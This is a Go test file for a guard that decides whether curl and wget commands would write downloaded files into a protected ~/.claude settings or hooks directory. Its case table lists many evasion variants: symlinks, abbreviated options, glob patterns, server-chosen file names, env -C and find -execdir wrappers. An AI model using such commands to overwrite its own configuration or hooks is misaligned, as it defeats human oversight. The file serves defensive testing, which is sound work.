package engine

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

// TestDownloadNameFromURL: curl -O and wget write a file named after the
// URL in the working directory (or curl --output-dir, wget -P). In a
// protected directory that file is a protected path.
func TestDownloadNameFromURL(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	claude := filepath.Join(home, ".claude")
	if err := os.MkdirAll(filepath.Join(claude, "hooks"), 0o755); err != nil {
		t.Fatal(err)
	}
	prefixes := []string{claude + "/settings.json", claude + "/hooks"}
	// R7: a wget -x -nH or -r -nH path with more than 64
	// parts is denied at once (it took 8 s, tail by tail); up to 64 parts
	// each tail is still resolved, so a link below the output directory
	// that leads to a protected directory is followed.
	other := t.TempDir()
	if err := os.Symlink(claude, filepath.Join(other, "lnk")); err != nil {
		t.Fatal(err)
	}
	deep := strings.Repeat("a/", 70)
	mid := strings.Repeat("a/", 60)
	huge := strings.Repeat("a/", 2000)
	cases := []struct {
		cwd  string
		cmd  string
		want bool
	}{
		{home, "wget -x -nH https://x.test/" + deep + ".claude/settings.json", true},
		{home, "wget -r -nH https://x.test/" + huge, true},
		{other, "wget -x -nH https://x.test/" + huge + "x.json", true},
		{other, "wget -r -nH https://x.test/" + huge, true},
		{other, "wget -x -nH --cut-dirs=70 https://x.test/" + deep + "x.json", true},
		{other, "wget -x -nH https://x.test/" + mid + "x.json", false},
		{other, "wget -r -nH https://x.test/lnk/settings.json", true},
		{other, "wget -m -nH https://x.test/lnk/settings.json", true},
		{other, "wget -r -nH --cut-dirs=1 https://x.test/x/lnk/settings.json", true},
		{other, "wget -x -nH https://x.test/" + mid + "lnk/settings.json", true},
		// R12 (checked with GNU wget 1.25): the server can answer other.json
		// as HTML with a link to /lnk/settings.json, and wget -r -nH then
		// writes through lnk into ~/.claude.
		{other, "wget -r -nH https://x.test/lnk/other.json", true},
		{other, "wget -x -nH https://x.test/lnk/other.json", false},
		// -x after -nd turns directories back on; -e add_hostdir=off is -nH.
		{home, "wget -nd -x -nH https://x.test/.claude/settings.json", true},
		{home, "wget -x -e add_hostdir=off https://x.test/.claude/settings.json", true},
		{home, "wget -x -nd https://x.test/.claude/settings.json", false},
		// R8 (checked with GNU wget 1.25): a boolean long
		// option takes a value, and --directories / --host-directories
		// are the long names of -x / -nd and -nH.
		{claude, "wget --spi=no https://x.test/settings.json", true},
		{claude, "wget --spider=off https://x.test/settings.json", true},
		{claude, "wget --spider -e spider=off https://x.test/settings.json", true},
		{claude, "wget --spider https://x.test/settings.json", false},
		{home, "wget --directories -nH https://x.test/.claude/settings.json", true},
		{home, "wget --directori -nH https://x.test/.claude/settings.json", true},
		{home, "wget --directories=on -nH https://x.test/.claude/settings.json", true},
		{home, "wget -x --host-directories=off https://x.test/.claude/settings.json", true},
		{home, "wget -x --host-d=0 https://x.test/.claude/settings.json", true},
		{home, "wget -x --host-directories=on https://x.test/.claude/settings.json", false},
		{claude, "wget -r --directories=off -l 1 https://x.test/a/idx.html", true},
		{home, "wget -x -nH --directories=off https://x.test/.claude/settings.json", false},
		{claude, "curl -sO https://x.test/settings.json", true},
		{claude, "curl -fsSLO https://x.test/a/settings.json?v=1", true},
		{claude, "curl --remote-name https://x.test/settings.json", true},
		{claude, "curl -O --url https://x.test/settings.json", true},
		{claude, "curl -O 'https://x.test/{a,settings}.json'", true},
		{home, "curl -O --output-dir .claude https://x.test/settings.json", true},
		{home, "curl -O --output-dir .claude/hooks https://x.test/pre.sh", true},
		{claude + "/hooks", "curl -OJ https://x.test/dl", true},
		{claude, "wget https://x.test/settings.json", true},
		{claude, "wget -q https://x.test/settings.json?x=1", true},
		{home, "wget -P .claude https://x.test/settings.json", true},
		{home, "wget -P .claude/hooks https://x.test/", true},
		{claude + "/hooks", "wget --content-disposition https://x.test/dl", true},
		{home, "env -C .claude curl -O https://x.test/settings.json", true},
		{home, "wget -P .claude https://x.test/settings%2ejson", true},
		{home, "find . -maxdepth 0 -execdir wget -P .claude https://x.test/settings.json ;", true},
		// Review round: server names in the parent of a protected
		// file, scheme-less URLs, several transfers, globs, wget -x/-r.
		{claude, "curl -OJ https://x.test/dl", true},
		{claude, "curl -OJ \"$URL\"", true},
		{claude, "wget --content-disposition https://x.test/dl", true},
		{claude, "wget --trust-server-names https://x.test/dl", true},
		{home, "curl -OJ --output-dir .claude https://x.test/dl", true},
		{claude, "curl -O x.test/settings.json", true},
		{claude, "wget x.test/settings.json", true},
		{home, "wget -P .claude x.test/settings.json", true},
		{home, "curl -O --output-dir .claude https://x.test/settings.json -: -O --output-dir /tmp https://x.test/other.json", true},
		{claude, "curl -O https://x.test/settings.json -: -O --output-dir /tmp https://x.test/other.json", true},
		{claude, "curl -g https://x.test/a -: -O 'https://x.test/s[e]ttings.json'", true},
		{claude, "curl -g --no-globoff -O 'https://x.test/settings.jso[n-n]'", true},
		{claude, "curl -O 'https://x.test/{a/settings.json,b}'", true},
		{claude, "curl -O 'https://x.test/settings.json{#a,}'", true},
		{claude, "curl -o '#1.json' 'https://x.test/{settings,other}'", true},
		{home, "curl --output-dir .claude -o '#1.json' 'https://x.test/{settings,other}'", true},
		{home, "wget -nH -x https://x.test/.claude/settings.json", true},
		{home, "wget -r -nH https://x.test/.claude/settings.json", true},
		{home, "wget -rnH https://x.test/", true},
		{home, "wget -x -nH --cut-dirs=1 https://x.test/a/.claude/settings.json", true},
		{"/tmp", "curl -O --output-dir \"$D\" https://x.test/settings.json", true},
		{"/tmp", "wget -P \"$D\" https://x.test/settings.json", true},
		{claude, "wget -qnd -r https://x.test/", true},
		// Review round 2.
		{"/tmp", "curl -O -J --output-dir ~/.claude https://x.test/dl", true},
		{"/tmp", "wget --content-disposition -P ~/.claude https://x.test/dl", true},
		{"/tmp", "curl -o '#1.json' 'https://x.test/{" + claude + "/settings,x}'", true},
		{home, "curl -o '#1.json' 'https://x.test/{.claude/settings,x}'", true},
		{claude, "curl -O https://x.test/settings.json -: --no-remote-name https://x.test/ok", true},
		{claude, "wget --spider --no-spider https://x.test/settings.json", true},
		{claude, "wget --proxy https://x.test/settings.json", true},
		{claude, "wget --cookie https://x.test/settings.json", true},
		{claude, "wget --content-disp https://x.test/dl", true},
		{claude, "wget -e content_disposition=on https://x.test/dl", true},
		{"/tmp", "wget -e dir_prefix=" + claude + " https://x.test/settings.json", true},
		{claude, "wget -i /tmp/urls.txt", true},
		{claude, "curl -K /tmp/curl.cfg", true},
		{claude, "curl -O $'https://x.test/settings.json'", true},
		{claude, "wget $'https://x.test/settings.json'", true},
		{home, "wget -x -nH --default-page=settings.json https://x.test/.claude/", true},
		// Must stay not denied.
		{home, "wget -e robots=off https://x.test/settings.json", false},
		{home, "wget -i /tmp/urls.txt", false},
		{claude, "wget --proxy=off -O /tmp/o https://x.test/settings.json", false},
		{claude, "wget --spider https://x.test/settings.json", false},
		// R11 (curl 8.23): -O fills the entry of the URL, and the
		// --no-remote-name after it finds no free entry: the file is
		// saved. --no-remote-name after the URL turns it off.
		{claude, "curl -O --no-remote-name https://x.test/settings.json", true},
		{claude, "curl --remote-name-all https://x.test/settings.json --no-remote-name", false},
		{claude, "curl -O --data-raw https://x.test/settings.json https://x.test/other.json", false},
		{claude, "curl -O --socks5 x.test/settings.json https://x.test/other.json", false},
		{claude, "wget --base https://x.test/settings.json https://x.test/other.json -O /tmp/o", false},
		{claude, "curl -O 'https://x.test/{a,b}.json'", false},
		{claude, "curl -O 'https://x.test/[1-3].json'", false},
		{claude, "curl -O 'https://x.test?a=/settings.json'", false},
		{home, "wget -r https://x.test/.claude/settings.json", false},
		{"/tmp", "curl -s --output-dir \"$D\" https://x.test/settings.json", false},
		{home, "curl -OJ https://x.test/dl", false},
		{claude, "curl -s https://x.test/settings.json", false},
		{claude, "curl -s https://x.test/settings.json -o /tmp/s.json", false},
		{claude, "curl -sO https://x.test/other.json", false},
		{claude, "curl -gO 'https://x.test/{a,b}.json'", false},
		{claude, "wget -O /tmp/s.json https://x.test/settings.json", false},
		{claude, "wget -qO- https://x.test/settings.json", false},
		{home, "curl -O https://x.test/settings.json", false},
		{home, "wget https://x.test/settings.json", false},
		{claude, "curl -O \"$URL\"", false},
		{claude, "curl -e https://x.test/settings.json -o /tmp/a https://x.test/a", false},
		{home, "wget --content-disposition https://x.test/dl", false},
	}
	for _, c := range cases {
		p := map[string]interface{}{"command": c.cmd, "cwd": c.cwd}
		start := time.Now()
		if got := protectHit(t, "Bash", "", p, prefixes); got != c.want {
			t.Errorf("cwd %s: %.80q: hit = %v, want %v", c.cwd, c.cmd, got, c.want)
		}
		// Before R7 the 2000-part path took 8 s (the check budget).
		if d := time.Since(start); d > 4*time.Second && !raceEnabled {
			t.Errorf("cwd %s: %.80q: took %v", c.cwd, c.cmd, d)
		}
	}
}
